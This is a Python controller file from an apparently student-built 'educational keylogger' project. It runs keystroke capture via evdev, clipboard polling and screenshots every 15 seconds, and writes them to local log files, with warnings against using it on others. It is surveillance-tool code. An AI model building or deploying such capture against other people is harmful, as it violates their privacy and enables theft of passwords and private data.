"""
main.py
-------
Educational Keylogger — Unified Controller
Runs keystroke logging, clipboard monitoring, and screenshot
capture simultaneously in separate threads.

EDUCATIONAL USE ONLY. Runs only on the user's own machine.
Press ESC to stop all modules cleanly.

Tools: Python, evdev, pyperclip, Pillow, flameshot
"""

import threading
import datetime
from pathlib import Path

from keystroke_logger import KeystrokeLogger
from clipboard_logger import ClipboardLogger
from screenshot_logger import ScreenshotLogger


BANNER = """
╔══════════════════════════════════════════════════════════════╗
║           EDUCATIONAL KEYLOGGER — PBL PROJECT               ║
║                                                              ║
║  Modules:                                                    ║
║    [1] Keystroke Logger   (evdev — kernel-level capture)     ║
║    [2] Clipboard Monitor  (xclip — polls every 1 second)    ║
║    [3] Screenshot Capture (flameshot — every 15 seconds)     ║
║                                                              ║
║  Press ESC to stop all modules.                              ║
║  All logs saved to: logs/                                    ║
║                                                              ║
║  ⚠  FOR EDUCATIONAL USE ONLY — DO NOT USE ON OTHERS          ║
╚══════════════════════════════════════════════════════════════╝
"""

LOG_DIR = Path(__file__).parent.parent / "logs"


def main():
    print(BANNER)

    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"[Main] Session started at {ts}")
    print(f"[Main] Log directory: {LOG_DIR.resolve()}\n")

    # Shared stop signal — when ESC is pressed, all modules stop
    stop_event = threading.Event()

    # Initialize all three modules
    keystroke = KeystrokeLogger(
        log_path=LOG_DIR / "keystrokes.log",
        device_path="/dev/input/event2",
        stop_event=stop_event
    )

    clipboard = ClipboardLogger(
        log_path=LOG_DIR / "clipboard.log",
        poll_interval=1.0,
        stop_event=stop_event
    )

    screenshot = ScreenshotLogger(
        save_dir=LOG_DIR / "screenshots",
        interval=15.0,
        stop_event=stop_event
    )

    # Run clipboard and screenshot in background threads
    clip_thread = threading.Thread(
        target=clipboard.start, name="ClipboardThread", daemon=True
    )
    screen_thread = threading.Thread(
        target=screenshot.start, name="ScreenshotThread", daemon=True
    )

    clip_thread.start()
    screen_thread.start()

    print("-" * 60)

    # Keystroke logger runs in main thread (blocks until ESC)
    keystroke.start()

    # ESC was pressed — stop everything
    stop_event.set()
    print("\n" + "-" * 60)

    # Wait briefly for threads to finish
    clip_thread.join(timeout=3)
    screen_thread.join(timeout=3)

    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    print(f"\n[Main] All modules stopped at {ts}")
    print(f"[Main] Logs saved to:")
    print(f"  Keystrokes:   {LOG_DIR / 'keystrokes.log'}")
    print(f"  Clipboard:    {LOG_DIR / 'clipboard.log'}")
    print(f"  Screenshots:  {LOG_DIR / 'screenshots'}/")
    print(f"\n[Main] Session complete.\n")


if __name__ == "__main__":
    main()
